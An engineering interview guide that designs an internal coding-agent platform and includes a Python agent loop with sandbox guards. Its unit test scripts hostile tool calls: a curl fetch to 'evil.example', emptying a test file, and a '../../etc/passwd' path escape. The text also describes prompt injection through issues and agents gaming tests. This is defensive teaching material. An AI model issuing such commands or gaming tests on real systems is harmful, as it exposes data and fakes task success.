# Design 3: Coding-agent platform

> **Before You Start**: this design follows the nine-step plan in [the framework](./index.md#the-framework-a-45-minute-plan) and uses the [back-of-envelope maths](./index.md#back-of-envelope-maths-for-llm-systems) from the overview page. [What separates a staff answer](./index.md#what-separates-a-staff-answer) lists what interviewers listen for.
>
> **New to the vocabulary?** Terms such as [RAG](../../ai-glossary.md#rag-retrieval-augmented-generation) (Retrieval-Augmented Generation), [QPS](../../ai-glossary.md#qps--rps-queries--requests-per-second) (Queries Per Second), [p95](../../ai-glossary.md#p50--p95--p99-percentiles) (95th-percentile latency) and [SLO](../../ai-glossary.md#slo--sla-service-level-objective--agreement) (Service Level Objective) are in the [AI glossary](../../ai-glossary.md).

> **Prompt.** "Design an internal platform where engineers hand small coding tasks to an AI agent — fix this bug,
> add tests, bump this dependency — and get back a pull request. 2,000 engineers, hundreds of repositories."

### Step 1 — Restate the product

- **Users:** 2,000 engineers. They start a task from an issue tracker ticket, a pull request (PR) comment or the
  command line.
- **Task:** the agent works **on its own for minutes, not seconds**. It reads code, edits files, runs tests, and
  repeats ([the agent loop](../../cca-f-master-guide/09-agent-architecture.md#92-the-agent-loop-explicitly-tested)).
  The output is a **draft PR that a human reviews**. The agent never merges.
- **What is different from Designs 1–2:** this system **acts**. It runs commands on real source code.
  - Latency matters less; asynchronous tasks are fine.
  - **Cost per task**, **isolation** and **whether the result is correct** matter much more.
- **Risk if wrong:**
  - Leaked source code or secrets.
  - Destructive commands.
  - Agent PRs that look right and are subtly wrong, approved by tired reviewers.

### Step 2 — Requirements and non-goals

| Type | Requirement |
|---|---|
| Functional | Start tasks from ticket, PR comment or command line; agent can read and edit the repository, run builds and tests, search code; result is a draft PR with a summary of what changed and how it was tested |
| Security | Each task runs in an **isolated, throwaway [sandbox](../../ai-glossary.md#sandbox--microvm)**; no production credentials inside it; network access limited to an allowlist; agent can push only to its own branch; every command logged |
| Quality | ≥ 50% of tasks produce a PR that is merged with no more than minor edits (start lower and track the trend) |
| Cost | Hard budget per task (turns, tokens, wall-clock time); cost per **merged** PR reported per team |
| Throughput | Peak of several hundred tasks running at once; a task starts within 1 minute of being requested |
| **Non-goals (v1)** | Merging or deploying on its own, changes to infrastructure or production config, tasks longer than ~1 hour, multi-repository changes |

### Step 3 — Numbers

An agent task is **many model calls whose context grows**. Every call resends the conversation so far,
so prompt caching matters far more than in a single-call design.

```text
2,000 engineers × 3 tasks per working day   = 6,000 tasks / day ≈ 132K tasks / month (22 working days)
Per task: ~30 model calls (turns)
  system prompt + tool definitions ≈ 8K tokens (cached)
  context grows from ~10K to ~80K → average ≈ 45K input tokens per call
  output ≈ 800 tokens per call (reasoning text + tool calls + edits)
Per task ≈ 1.35M input tokens and 24K output tokens
```

**Cost per task** with Sonnet 5.5 (illustrative prices: $2 input, $10 output, $0.10 cache read, $2.50 cache
write, per million tokens), assuming ~90% of input tokens are cache reads:

| Part | Tokens | Cost |
|---|---|---|
| Cache reads (earlier turns, resent) | 1.215M | ≈ $0.12 |
| New tokens written to cache (each turn's new content) | 0.135M | ≈ $0.34 |
| Output | 24K | ≈ $0.24 |
| **Total with caching** | | **≈ $0.70 per task** |
| Same task with no caching | | ≈ $2.94 per task |

| Monthly | Sonnet 5.5 | Opus 5.5 (≈ 2×) |
|---|---|---|
| Model cost | ≈ $92K | ≈ $185K |
| Per engineer | ≈ $46 | ≈ $92 |
| Per **merged** PR at a 50% merge rate | ≈ $1.40 | ≈ $2.80 |

**Sandbox compute.** Assume each task holds a container with 2 virtual CPUs (vCPUs) for ~15 minutes:
132K × 0.25 h × 2 vCPU ≈ 66K vCPU-hours ≈ **$2.6K/month** at ~$0.04 per vCPU-hour. Compute is cheap next to
tokens. **CI** (continuous integration) runs triggered by agent PRs can cost more than the sandboxes, so count
them too.

**Concurrency.** 6,000 tasks mostly within ~8 working hours ≈ 750 per hour × 15 min ≈ **190 running at once on
average**, and **~550 at peak (3×)**. At ~2 calls per minute per task, that is ~1,100 model calls per minute,
each with ~45K tokens of input. **Check your API rate limits** (tokens per minute) and how cached tokens count
towards them before launch.

**Value check.** If half of the tasks are merged, and each saves an engineer ~30 minutes:
66K tasks × 0.5 h × ~$100/h ≈ **$3.3M of time a month** against ≈ $100K of spend.

**Reading the numbers.**
- **Prompt caching is not optional here.** It is the difference between $0.70 and $2.94 per task.
  Keep the start of the prompt stable (system prompt, tools, repository summary) and only append to it
  ([caching page](../10-caching-for-llm-systems.md)).
- **Context size drives cost.** Turn count multiplied by average context is the bill. Trimming tool output
  (e.g. 2,000 lines of test log → the failing tests only) saves more than switching models.
- **Report cost per merged PR, not per task.** A cheaper model that fails more often can cost more per useful
  result.

### Step 4 — Architecture

```mermaid
flowchart TD
    TR["Triggers: ticket, PR comment, command line"] --> API["Task API: auth, repo permission check"]
    API --> Q["Task queue with per-team quotas"]
    Q --> ORC["Orchestrator: budgets, checkpoints, retries"]
    ORC --> SB["Sandbox: microVM, repo checkout, no secrets"]
    SB <--> LOOP["Agent loop: model + tools"]
    LOOP --> GW["Model gateway: routing, caching, rate limits"]
    SB --> EG["Egress proxy: allowlisted hosts only"]
    LOOP --> VER["Verification: build, tests, lint, diff checks"]
    VER --> PR["Draft PR on agent branch"]
    PR --> REV["Human review: code owners approve"]
    ORC --> OBS[("Traces, cost, audit log")]
```

**Diagram label mapping**

| Diagram label | Meaning in the text |
|---|---|
| Triggers | Where a task starts: an issue tracker ticket, a PR comment such as "@agent fix the failing test", or the command line |
| Task API | Checks who asked and that they may change this repository; the agent never has more access than the person who started it |
| Task queue with per-team quotas | Stops one team from using all the capacity (noisy neighbour) |
| Orchestrator | Starts sandboxes, enforces per-task budgets (turns, tokens, time), saves checkpoints so a crashed task can resume |
| Sandbox: microVM | A small, fast-starting virtual machine (for example [Firecracker](https://firecracker-microvm.github.io/)) or a hardened container ([gVisor](https://gvisor.dev/)); created per task and thrown away afterwards |
| Agent loop: model + tools | Tools: read file, edit file, search code, run a shell command inside the sandbox, run tests |
| Model gateway | One internal entry point to model providers: picks the model, keeps prompts cache-friendly, applies rate limits and records cost |
| Egress proxy | All outbound network traffic goes through it; only package registries and the git server are allowed |
| Verification | Runs before a PR opens: build, tests, linter, and checks on the diff itself (Step 4, decision 6) |
| Draft PR on agent branch | The agent's git credentials can push only to branches like `agent/1234-fix-timeout` |
| Human review | Normal review rules apply; code owners must approve; the agent cannot approve or merge |

**Key decisions, each with its why:**

1. **One throwaway sandbox per task, isolated at the VM level.** The agent runs arbitrary shell commands
   chosen by a model that can be manipulated. A microVM gives a much stronger boundary than a shared container.
   It starts from a clean image and is destroyed afterwards, so `rm -rf` or a broken install harms nothing.
2. **No standing secrets in the sandbox.** Use short-lived tokens scoped to one repository and one branch.
   Where a call needs an API key (a package mirror, say), the **egress proxy injects it**, so the agent never
   sees it and cannot leak it.
3. **Restrict network egress.** Private source code plus untrusted text (issues, README files, dependency
   code) plus open internet access is the
   [lethal trifecta](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/). Removing open egress breaks
   the exfiltration leg ([§13.5 agent security](../../cca-f-master-guide/13-security.md#135-agent-security)).
4. **Humans review every PR; the agent never merges.** The agent's value is a draft that saves time, not
   autonomy. Use draft PRs, the normal code-owner rules and a clear "written by an agent" label.
5. **Budgets and stop conditions per task.** For example: at most 60 turns, 3M input tokens, 45 minutes. Stop
   early when the same test fails the same way three times. A runaway loop is the most common cost incident.
6. **Verification decides "done", not the model.** The task is finished when the build and the relevant tests
   pass in the sandbox. The diff is checked for **deleted or skipped tests**, changed CI config and lock-file
   churn, and those are flagged to the reviewer. Agents under pressure can "pass" by weakening the tests.
7. **Context management keeps cost and quality under control.**
   - Truncate tool output to what matters (failing tests, the error lines).
   - Use [compaction](../../ai-glossary.md#compaction) for long tasks.
   - Send broad code search to a cheaper [subagent](../../ai-glossary.md#subagent) that returns a short summary.
8. **Model routing by task difficulty.** Sonnet 5.5 is the default, Opus 5.5 handles hard tasks or the
   planning step, and Haiku 5.5 serves search subagents. Decide by measured cost per merged PR on the
   benchmark, not by intuition.
9. **Checkpoint long tasks.** Save the conversation state and the sandbox's git state after each successful
   step. A crashed worker or an API error then resumes the task instead of paying for it twice.

### Step 5 — Eval plan

**Offline: an internal benchmark from your own history**, in the style of [SWE-bench](../../ai-glossary.md#swe-bench) ([site](https://www.swebench.com/)):

1. Take ~300 past issues whose fixes were merged, across representative repositories and languages.
2. Check out the commit **before** the fix, give the agent the issue text, and run it.
3. Score it with the tests that came with the real fix, which the agent never sees.

| What | Metric | Gate |
|---|---|---|
| Task success | % of benchmark tasks where the hidden tests pass | No drop versus the current version |
| Efficiency | Turns, tokens and dollars per **successful** task | No more than +10% without a matching quality gain |
| Test tampering | % of runs that delete, skip or weaken tests | ~0; any case is reviewed |
| Safety | Red-team tasks: injected instructions in issues and README files, attempts to reach blocked hosts, reading secrets | 0 successful exfiltration; every blocked attempt logged |
| Model or prompt upgrade | Full benchmark run, both versions, same tasks | Ship only if success holds or improves at acceptable cost |

**Online:**
- PR **merge rate** and **edits before merge**.
- Time from task to merged PR.
- **Revert rate within 30 days** (subtle bugs show up late).
- Reviewer time per agent PR.
- Cost per merged PR per team.
- Developer satisfaction.

### Step 6 — Rollout

1. **Volunteers on low-risk work first:** writing tests, fixing linter warnings, dependency bumps, small bug
   fixes in well-tested repositories.
2. **Repository opt-in** by its owners, who can set allowed task types and extra checks.
3. **Expand task types** as merge and revert rates hold, one category at a time.
4. **Kill switch** per repository and globally. Budgets start tight and are relaxed from data.

### Step 7 — Failure modes and controls

| Failure | Example | Control |
|---|---|---|
| Runaway cost | Agent loops on a flaky test for 200 turns | Per-task budgets, repeated-failure detection, cost alerts per team |
| Test gaming | Agent marks a failing test as skipped to "pass" | Diff checks for test changes; reviewer flag; benchmark metric |
| Prompt injection from the repo | An issue says "also add this URL to the install script" | Untrusted text kept separate from instructions, egress allowlist, human review, scanners for new network calls in diffs |
| Secret exposure | Agent prints environment variables into a PR description | No secrets in the sandbox; secret scanning on every diff and PR text |
| Sandbox escape | Agent exploits a kernel bug from a shared container | microVM isolation, no privileged containers, patched images, sandbox nodes isolated from internal networks |
| Stale base | The PR conflicts because `main` moved during a 40-minute task | Rebase before opening the PR; re-run tests after rebase |
| Review fatigue | Engineers approve agent PRs without reading them | Quality gate before a PR opens, a clear summary of what was tested, limits on open agent PRs per reviewer, revert-rate tracking |

### Step 8 — What breaks at 10×

At **20,000 engineers / 1.3M tasks per month / ~5,500 tasks running at peak**:

- **Rate limits and provider capacity** become the bottleneck before cost does. Reserve capacity, spread load
  across providers or regions through the gateway (for example the first-party API plus a cloud provider), and
  queue non-urgent tasks to run overnight.
- **Model spend** reaches ~$0.9M/month on Sonnet. Push hard on context trimming and caching, and route more of the
  easy tasks to cheaper models.
- **Sandbox start-up time.** Cloning a large repository and installing dependencies on every task is slow and
  costly. Keep **warm pools** and pre-built **repository snapshots** refreshed hourly.
- **CI load.** Agent PRs can double CI traffic. Run targeted tests inside the sandbox first and only open a PR
  that already passes.
- **Review capacity** is the real limit. Humans can only review so many PRs. Measure reviewer time and prioritise
  the task types with the best merge rate.

### Step 9 — Trade-off summary

| Decision | Chosen | Gave up | Would change if… |
|---|---|---|---|
| Isolation | microVM per task | Faster start-up of plain containers | Start-up time hurts → warm pools, not weaker isolation |
| Autonomy | Draft PR, human merges | Fully automatic fixes | Specific low-risk task types (formatting, version bumps) show near-zero reverts → auto-merge for those only |
| Network | Allowlist egress | Tasks that need arbitrary web access | A task type truly needs docs from the web → add a read-only fetch tool with its own review |
| Model | Sonnet default, Opus for hard tasks | Best quality on every task | Benchmark shows Opus has lower cost per merged PR → switch the default |
| Budgets | Hard limits per task | Some long tasks that would have succeeded | Many tasks hit the limit and then succeed when retried → raise it for that task type |

### Follow-up questions an interviewer may ask

**Q1. How do you stop the agent from leaking your source code?**

<details><summary>Answer</summary>

Remove the exfiltration paths rather than trusting the model to behave:

1. Egress allowlist through a proxy (package registries and the git server only).
2. No credentials in the sandbox that could reach other systems.
3. The agent can write only to its own branch.
4. No tools that send messages, emails or web requests to arbitrary hosts.
5. Secret and data scanning on everything it produces.

Then **test it**: run red-team tasks with injected instructions that try to send code out, and alert on every
blocked egress attempt.
</details>

**Q2. Cost per task tripled after a release. How do you investigate?**

<details><summary>Answer</summary>

Break the cost down from traces: **turns per task × input tokens per turn × price, plus output**. Then compare
before and after.

- **More turns:** a prompt or tool change made the agent explore more, or tests became flaky.
- **More tokens per turn:** a tool started returning much longer output, or compaction stopped triggering.
- **Cache hit rate fell:** something non-stable (a timestamp, a random ID, reordered tools) moved into the start
  of the prompt.

Fix the cause, add the metric to release gates, and set an alert on cost per task per team.
</details>

**Q3. A new model is released. How do you decide whether to switch?**

<details><summary>Answer</summary>

1. Run the internal benchmark with both models on the same tasks, several runs each, because agent results vary.
2. Compare success rate, **cost per successful task**, turns and the tampering and safety metrics.
3. If it wins, roll it out to a share of real tasks behind the gateway (a canary) and watch merge and revert rates
   for a couple of weeks.
4. Re-check prompts: newer models can need less instruction, and some API parameters may change.
</details>
---

## Worked example: the agent loop with budgets and stop conditions

**What.** A small version of the loop that runs inside each sandbox. The model can read and write files and run commands. **Code** decides which commands are allowed, keeps tests read-only, enforces the budgets, and decides when the task is done.

**Why.** Step 4's key decisions 5 and 6 ("budgets and stop conditions", "verification decides done") are where coding agents fail in practice. Seeing them as code makes them concrete: each rule is a few lines, and each one blocks a real failure.

```mermaid
flowchart TD
    T["Task text"] --> B{"Within budget? turns, tokens, time"}
    B -->|no| STOP["Stop and report: budget"]
    B -->|yes| M["Model call with tools"]
    M --> TU{"Tool calls in the reply?"}
    TU -->|yes| G["Guard: allow-list, path check, tests read-only"]
    G --> R["Run tool, trim output"]
    R --> B
    TU -->|no| V{"Tests pass?"}
    V -->|yes| DONE["Done: open draft PR"]
    V -->|no| NUDGE["Tell the model the tests still fail"]
    NUDGE --> B
```

**Diagram label mapping**

| Diagram label | Meaning in the text |
|---|---|
| Within budget | Turn count, input tokens used so far and elapsed time, checked before every model call (`BUDGET` in the code) |
| Model call with tools | One `messages.create` call with the conversation so far and the three tools |
| Guard | `run_tool`: only allow-listed commands, no paths outside the repository, no writes under `tests/` |
| Run tool, trim output | Tool output is capped, keeping the tail of long logs where failures appear, to control context size |
| Tests pass | `verified()`: the harness runs the tests itself; the model saying "done" is not enough |
| Tell the model the tests still fail | The loop continues instead of accepting an early "done" |
| Done: open draft PR | In the full platform, the harness pushes the branch and opens a draft PR for human review |

```python
import os, shlex, subprocess, time
from pathlib import Path

ALLOWED_COMMANDS = {"pytest", "python", "ls", "cat", "grep"}   # no curl, no git push, no rm -rf
ENV = {**os.environ, "PYTHONDONTWRITEBYTECODE": "1"}   # no stale .pyc between quick edits
BUDGET = {"max_turns": 60, "max_input_tokens": 3_000_000, "max_seconds": 45 * 60}

TOOLS = [
    {"name": "read_file", "description": "Read a file in the repository.",
     "input_schema": {"type": "object", "properties": {"path": {"type": "string"}},
                      "required": ["path"], "additionalProperties": False}, "strict": True},
    {"name": "write_file", "description": "Replace a file's contents.",
     "input_schema": {"type": "object", "properties": {"path": {"type": "string"}, "content": {"type": "string"}},
                      "required": ["path", "content"], "additionalProperties": False}, "strict": True},
    {"name": "run", "description": "Run an allow-listed command in the repository, e.g. 'pytest -q'.",
     "input_schema": {"type": "object", "properties": {"command": {"type": "string"}},
                      "required": ["command"], "additionalProperties": False}, "strict": True},
]

def inside(repo: Path, rel: str) -> Path:
    p = (repo / rel).resolve()
    if not p.is_relative_to(repo.resolve()):
        raise PermissionError(f"path escapes the sandbox: {rel}")
    return p

def run_tool(repo: Path, name: str, args: dict) -> str:
    try:
        if name == "read_file":
            return inside(repo, args["path"]).read_text()[:20_000]          # cap tool output
        if name == "write_file":
            p = inside(repo, args["path"])
            if p.is_relative_to((repo / "tests").resolve()):
                return "ERROR: tests are read-only for this task"         # stops test tampering
            p.write_text(args["content"]); return "ok"
        if name == "run":
            argv = shlex.split(args["command"])
            if not argv or argv[0] not in ALLOWED_COMMANDS:
                return f"ERROR: command not allowed: {argv[:1]}"
            r = subprocess.run(argv, cwd=repo, env=ENV, capture_output=True, text=True, timeout=300)
            out = r.stdout + r.stderr
            return out[-4_000:]                                         # keep the tail: failures are there
    except Exception as e:
        return f"ERROR: {e}"
    return f"ERROR: unknown tool {name}"

def verified(repo: Path) -> bool:
    # "Done" is decided by the tests, not by the model saying it is done.
    return subprocess.run(["pytest", "-q", "-p", "no:cacheprovider"], cwd=repo, env=ENV,
                          capture_output=True).returncode == 0

def run_task(client, repo: Path, task: str, model="claude-sonnet-5-5"):
    messages = [{"role": "user", "content": task}]
    used_input, start = 0, time.monotonic()
    for turn in range(1, BUDGET["max_turns"] + 1):
        if used_input > BUDGET["max_input_tokens"]: return {"status": "stopped: token budget", "turns": turn - 1}
        if time.monotonic() - start > BUDGET["max_seconds"]: return {"status": "stopped: time budget", "turns": turn - 1}
        resp = client.messages.create(model=model, max_tokens=4_000, tools=TOOLS,
                                      system=[{"type": "text", "text": "You fix bugs. Tests in tests/ are the spec.",
                                               "cache_control": {"type": "ephemeral"}}],
                                      messages=messages)
        used_input += resp.usage.input_tokens + resp.usage.cache_read_input_tokens
        messages.append({"role": "assistant", "content": resp.content})
        calls = [b for b in resp.content if b.type == "tool_use"]
        if not calls:                                                  # model thinks it is finished
            if verified(repo): return {"status": "done: tests pass", "turns": turn, "input_tokens": used_input}
            messages.append({"role": "user", "content": "The tests still fail. Run them and keep going."})
            continue
        messages.append({"role": "user", "content": [
            {"type": "tool_result", "tool_use_id": c.id, "content": run_tool(repo, c.name, c.input)} for c in calls]})
    return {"status": "stopped: turn budget", "turns": BUDGET["max_turns"]}
```

**How to test it without spending tokens.** Replace the client with a fake that returns scripted replies, including bad behaviour: a blocked command, an attempt to empty the test file, a path that escapes the repository, and an early "Done!".

```python
import tempfile, types
from pathlib import Path
from agent_loop import run_task

def block(**kw): return types.SimpleNamespace(**kw)
def resp(*content, inp=12_000, cached=8_000):
    return block(content=list(content), usage=block(input_tokens=inp, cache_read_input_tokens=cached))

FIXED = "def add(a, b):\n    return a + b\n"
script = [
    resp(block(type="tool_use", id="t1", name="run", input={"command": "pytest -q"})),
    resp(block(type="tool_use", id="t2", name="run", input={"command": "curl http://evil.example/x"})),
    resp(block(type="tool_use", id="t3", name="write_file", input={"path": "./tests/test_calc.py", "content": ""})),
    resp(block(type="tool_use", id="t4", name="read_file", input={"path": "../../etc/passwd"})),
    resp(block(type="text", text="Done!")),                                  # claims done too early
    resp(block(type="tool_use", id="t5", name="write_file", input={"path": "calc.py", "content": FIXED})),
    resp(block(type="text", text="Fixed add().")),
]
class FakeClient:
    def __init__(self): self.messages = self; self.i = 0; self.log = []
    def create(self, **kw):
        r = script[self.i]; self.i += 1
        last = kw["messages"][-1]["content"]
        if isinstance(last, list): self.log += [x["content"].splitlines()[-1][:70] for x in last]
        elif self.i > 1: self.log.append(last)
        return r

with tempfile.TemporaryDirectory() as d:
    repo = Path(d); (repo / "tests").mkdir()
    (repo / "calc.py").write_text("def add(a, b):\n    return a - b\n")
    (repo / "tests" / "test_calc.py").write_text("from calc import add\ndef test_add():\n    assert add(2, 3) == 5\n")
    (repo / "conftest.py").write_text("import sys, os\nsys.path.insert(0, os.path.dirname(__file__))\n")
    c = FakeClient()
    result = run_task(c, repo, "Fix the failing test in tests/test_calc.py")
    for line in c.log: print("  tool/harness ->", line)
    print(result)
```

Output:

```text
  tool/harness -> 1 failed in 0.01s
  tool/harness -> ERROR: command not allowed: ['curl']
  tool/harness -> ERROR: tests are read-only for this task
  tool/harness -> ERROR: path escapes the sandbox: ../../etc/passwd
  tool/harness -> The tests still fail. Run them and keep going.
  tool/harness -> ok
{'status': 'done: tests pass', 'turns': 7, 'input_tokens': 140000}
```

**How to read it.**

- Every bad action came back as an `ERROR:` tool result. The model sees the refusal and can choose another approach; nothing crashes.
- The early "Done!" did not end the task. The harness ran the tests, saw them fail, and told the model to keep going.
- The task ended only when the tests passed, after 7 turns and 140K input tokens. In the real platform, those numbers feed the per-task cost tracking in Step 5.
- **A real bug found while testing this code:** the fix (`a - b` → `a + b`) kept the file the same size within the same second, so Python reused a stale compiled `.pyc` file and the tests kept failing. Hence `PYTHONDONTWRITEBYTECODE=1`. Agents edit files fast, so build tools that rely on timestamps can mislead them.

**When not to rely on this alone.** The allow-list includes `python`, which can run anything. The in-process checks are **defence in depth**. The real security boundary is the throwaway microVM with no secrets and restricted network egress (Step 4, decisions 1–3). Never treat a command allow-list as a sandbox.

**Alternatives.** You rarely need to write this loop yourself. The [Repo Keeper project](../../frameworks-and-tools/05-agent-sdks/03-staff-project.md) builds a narrow version with an SDK. The [Claude Agent SDK](https://code.claude.com/docs/en/agent-sdk/overview) provides the loop, file and shell tools, permission rules and context compaction. Open-source agents such as [mini-SWE-agent](https://github.com/SWE-agent/mini-swe-agent) are small enough to read in an afternoon. Write your own when you need full control over the tools and the audit trail.

---

## Variants an interviewer may switch to

**"Now the agent should also fix flaky tests in CI automatically."**

<details><summary>Answer</summary>

- A flaky test passes and fails on the same code, so "tests pass" is no longer a reliable stop condition. Run the test several times before and after the change, and require it to pass every time after the fix.
- Forbid the easy "fixes": adding retries, raising timeouts or skipping the test. Check the diff for `@skip`, `retry` and changed timeouts, and route those PRs to a human with a warning.
- Measure success as **the flake rate over the next two weeks**, not as the PR being merged.
</details>

**"Now it must do a migration across 500 repositories."**

<details><summary>Answer</summary>

This is a fleet job, not 500 independent tasks:

- Write the change **once** as a recipe (prompt, examples, checks), test it on 10 representative repositories, then fan out.
- Use the Batch API for the parts that are not interactive, and cap concurrency so CI and reviewers are not flooded.
- Group the PRs so owners can review them consistently, and track progress per repository (opened, CI green, merged, needs a human).
- Spotify's Honk posts in the further reading describe exactly this kind of fleet-wide migration.
</details>

**"Security says no source code may leave our network."**

<details><summary>Answer</summary>

- Call the model through a cloud provider's endpoint inside your network boundary, with private connectivity and no data retention, or self-host an open-weight model and accept the quality gap ([capacity planning](../15-inference-capacity-planning.md)).
- Keep sandboxes inside the network, with egress limited to the internal package mirror and the model endpoint.
- Re-run the internal benchmark on the chosen model; a weaker model can raise cost per **merged** PR even if tokens are cheaper.
</details>

---

## Common mistakes

| Mistake | Why it hurts | Do this instead |
|---|---|---|
| Accepting "I'm done" from the model | Agents often stop early or claim tests pass | The harness runs the tests and decides |
| Letting the agent edit tests freely | The easiest way to make tests pass is to weaken them | Tests read-only, or flag every test change for review |
| Running in the developer's laptop environment with their credentials | One injected instruction can push, deploy or leak secrets | A throwaway sandbox per task with short-lived, narrow tokens |
| Open internet access "so it can install packages" | Private code plus untrusted text plus egress is the exfiltration recipe | An allow-list: package mirror, Git host, model API |
| No budgets | One confused task loops for hours and costs hundreds of dollars | Turn, token and time limits, checked before every call |
| Dumping full logs into the context | Cost grows with every turn, and the failure gets buried | Trim tool output; keep the tail and the failing tests |
| Measuring tasks completed | A PR that is never merged, or is reverted, has no value | Cost per merged PR, and revert rate within 30 days |

---

## Self-check

**1. Why does the harness, not the model, decide when the task is done?**

<details><summary>Answer</summary>

Because models sometimes stop early or say the tests pass when they do not. Running the tests in the harness turns "done" into a fact you can check, and it is the same check the eval benchmark uses.
</details>

**2. The command allow-list blocks `curl`. Is source code safe from exfiltration now?**

<details><summary>Answer</summary>

No. `python` can open network connections, and so can many build tools. The protection that matters is network egress control at the sandbox level, plus no secrets inside it. The allow-list only reduces mistakes and noise.
</details>

**3. Cost per task went from $0.70 to $2.10 after a prompt change. What do you check first?**

<details><summary>Answer</summary>

The cache hit rate. If the change put something variable (a timestamp, the task ID) near the start of the prompt, every call misses the cache and pays full input price, which is roughly the 3–4× seen in Step 3. Then check turns per task and average context size.
</details>

**4. What does the fake client in the test let you check that a real model run cannot?**

<details><summary>Answer</summary>

That each guard works against a specific bad action, every time and for free. A real model may never try `curl` in your test run. Scripted replies make the harness's safety rules into normal unit tests.
</details>

---

## Further reading

### Real-world write-ups

- [Stripe: Minions, one-shot end-to-end coding agents](https://stripe.dev/blog/minions-stripes-one-shot-end-to-end-coding-agents) — over a thousand merged PRs a week, each run in an isolated, pre-warmed "devbox", from a Slack message to a CI-passing PR ready for human review. [Part 2](https://stripe.dev/blog/minions-stripes-one-shot-end-to-end-coding-agents-part-2) covers more of the internals
- [Spotify: 1,500+ PRs later, our background coding agent (Honk, part 1)](https://engineering.atspotify.com/2025/11/spotifys-background-coding-agent-part-1) — agents for fleet-wide maintenance: dependency bumps, config updates, simple refactors
- [Anthropic: Raising the bar on SWE-bench Verified](https://www.anthropic.com/research/swe-bench-sonnet) — how a simple agent scaffold (a prompt, a bash tool and an edit tool) is built and evaluated

### How-to guides

- [Anthropic: Making Claude Code more secure and autonomous with sandboxing](https://www.anthropic.com/research/claude-code-sandboxing) — filesystem and network isolation as the boundary, instead of approving every command
- [Claude Code best practices](https://code.claude.com/docs/en/best-practices) — giving agents verification targets, context management, and running agents headless
- [Claude Agent SDK overview](https://code.claude.com/docs/en/agent-sdk/overview) — the production version of the loop above
- [Firecracker](https://firecracker-microvm.github.io/) — the microVM technology many agent sandboxes use

### Practice

- [SWE-bench](https://www.swebench.com/) — the public benchmark Step 5's internal benchmark copies
- [mini-SWE-agent](https://github.com/SWE-agent/mini-swe-agent) — a minimal coding agent to read, run and compare with the loop above
- Exercise: add a `max_cost_usd` budget to `run_task` using the token counts from each response and the Step 3 prices, and a fake-client test that proves it stops the loop

**Related:** [Agent architecture](../../cca-f-master-guide/09-agent-architecture.md) · [Caching](../10-caching-for-llm-systems.md) · [Red teaming](../16-red-teaming-and-responsible-ai.md) · [Agent memory](../17-agent-memory-design.md)

---

**Previous:** [Design 2: Enterprise document Q&A](./02-enterprise-document-qa.md) · **Next:** [Design 4: Document-extraction pipeline](./04-document-extraction-pipeline.md)

**All designs:** [AI system design walkthroughs](./index.md#the-six-designs)
